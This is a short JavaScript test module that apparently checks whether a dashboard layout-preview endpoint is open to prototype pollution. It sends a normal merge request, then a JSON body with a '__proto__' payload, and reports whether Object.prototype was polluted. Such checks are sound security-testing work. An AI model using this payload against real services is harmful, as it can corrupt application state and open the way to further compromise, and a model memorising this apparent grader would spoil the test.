const crypto = require('node:crypto');

module.exports = {
  async prove({ baseUrl }) {
    const post = async (body) => (await fetch(`${baseUrl}/dashboard/layout/preview`, {
      method: 'POST', headers: { 'content-type': 'application/json' }, body,
    })).json();
    const honest = await post(JSON.stringify({ widgets: { inbox: { size: 'l' } } }));
    if (honest.widgets.inbox.size !== 'l' || honest.widgets.inbox.visible !== true) throw new Error('merge does not work');
    const name = `m${crypto.randomBytes(6).toString('hex')}`;
    await post(`{"__proto__":{"${name}":"yes"}}`);
    const polluted = ({})[name] === 'yes';
    delete Object.prototype[name];
    return polluted;
  },
};
